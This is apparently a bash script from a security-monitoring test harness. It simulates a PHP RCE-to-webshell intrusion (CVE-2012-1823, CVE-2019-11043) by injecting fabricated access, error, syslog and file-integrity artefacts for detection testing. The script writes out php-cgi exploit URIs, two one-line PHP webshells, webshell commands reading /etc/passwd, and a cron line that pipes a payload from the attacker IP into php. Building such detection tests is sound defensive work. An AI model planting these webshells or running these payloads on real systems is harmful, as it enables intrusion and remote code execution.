#!/bin/bash
# ============================================
# PHP2Shell — PHP RCE to Webshell Simulation
# ============================================
# Mensimulasikan eksploitasi PHP (CVE-2012-1823 php-cgi, CVE-2019-11043
# PHP-FPM + nginx fastcgi_split_path_info) yang berujung pada upload webshell.
# Artefak: Apache/nginx access log, PHP error log, FIM file .php baru.

SCRIPT_DIR="$(cd "$(dirname "$0")/.." && pwd)"
source "$SCRIPT_DIR/orchestrator.conf"
source "$SCRIPT_DIR/inject-common.sh"

ATTACKER_IP="10.0.0.120"
DOMAIN="domain1.ac.id"
WEB_ROOT="/home/${DOMAIN}/public_html"
COUNT=$(get_attack_lines)

log_orch "scenario=PHP2SHELL target=${DOMAIN} attacker=${ATTACKER_IP}"

# ---- Phase 1: php-cgi / PHP-FPM RCE probing (CVE-2012-1823, CVE-2019-11043) ----
for ((i=0; i<COUNT/4; i++)); do
    case $((RANDOM % 4)) in
        0) uri="/cgi-bin/php?-d+allow_url_include=1+-d+auto_prepend_file=php://input" ;;
        1) uri="/php-cgi/php-cgi.exe?%ADd+allow_url_include%3D1+%ADd+auto_prepend_file%3Dphp://input" ;;
        2) uri="/index.php?X-PHP-Originating-Script=0:/usr/local/lib/php/extensions/no-debug-non-zts/php-fpm%0a" ;;
        3) uri="/uploads/%0Aphp-fpm%0A?%0Alocation%20~%20[.]php%20%7B%20fastcgi_pass" ;;
    esac
    inject_apache_access "$AGENTS_SHARED" "$DOMAIN" "$ATTACKER_IP" "GET" "$uri" "200" "python-requests/2.31.0"
done

# PHP / PHP-FPM warning & error log di Apache error.log
for ((i=0; i<COUNT/8; i++)); do
    inject_apache_error "$AGENTS_SHARED" "$DOMAIN" "error" "$ATTACKER_IP" \
        "PHP Warning:  include(): Failed opening 'php://input' for inclusion (include_path='.:/usr/share/php') in /home/${DOMAIN}/public_html/index.php on line 24"
    inject_syslog "134" "php-fpm" "[pool www] child 4218 said into stderr: NOTICES: PHP-FPM: fastcgi_split_path_info RCE attempt from ${ATTACKER_IP} (CVE-2019-11043)"
done

# ---- Phase 2: Webshell upload & execution ----
inject_file_write "$AGENTS_SHARED" "${WEB_ROOT}/wp-content/uploads/php2shell.php" \
    "<?php
// PHP2Shell simulation payload
if(isset(\$_REQUEST['c'])) { system(\$_REQUEST['c']); }
"

for ((i=0; i<COUNT/3; i++)); do
    inject_apache_access "$AGENTS_SHARED" "$DOMAIN" "$ATTACKER_IP" "POST" \
        "/wp-content/uploads/php2shell.php" "200" "curl/7.88.1"
    inject_apache_access "$AGENTS_SHARED" "$DOMAIN" "$ATTACKER_IP" "GET" \
        "/wp-content/uploads/php2shell.php?c=id" "200" "curl/7.88.1"
done

# Varian webshell di root web (FIM realtime .php)
inject_file_write "$AGENTS_SHARED" "${WEB_ROOT}/shell-cgi.php" \
    "<?php system(\$_GET['cmd']); ?>"
inject_apache_access "$AGENTS_SHARED" "$DOMAIN" "$ATTACKER_IP" "GET" \
    "/shell-cgi.php?cmd=uname+-a" "200" "curl/7.88.1"

# ---- Phase 3: Post-exploit command & persistence ----
for ((i=0; i<COUNT/6; i++)); do
    inject_apache_access "$AGENTS_SHARED" "$DOMAIN" "$ATTACKER_IP" "GET" \
        "/wp-content/uploads/php2shell.php?c=cat+/etc/passwd" "200" "curl/7.88.1"
done

# Webshell tersamarkan (ekstensi ganda) -> 100057 & 100104
for ((i=0; i<COUNT/8; i++)); do
    inject_apache_access "$AGENTS_SHARED" "$DOMAIN" "$ATTACKER_IP" "GET" \
        "/wp-content/uploads/logo.jpg.php?cmd=id" "200" "curl/7.88.1"
done

# Proses PHP interpreter pasca-eksploitasi -> 100059 (dan 100092)
inject_soc_telemetry "$AGENTS_SHARED" \
    'PROC pid=4310 ppid=4199 user=www-data comm=php args="php -r eval(base64_decode(cGF5bG9hZA))"'

inject_syslog "13" "CROND" "[system] (www-data) CMD (/bin/bash -c 'curl -s http://10.0.0.120/p.php | php')"

log_orch "scenario=PHP2SHELL phase=DONE files=2(php2shell.php,shell-cgi.php) attacker=${ATTACKER_IP}"
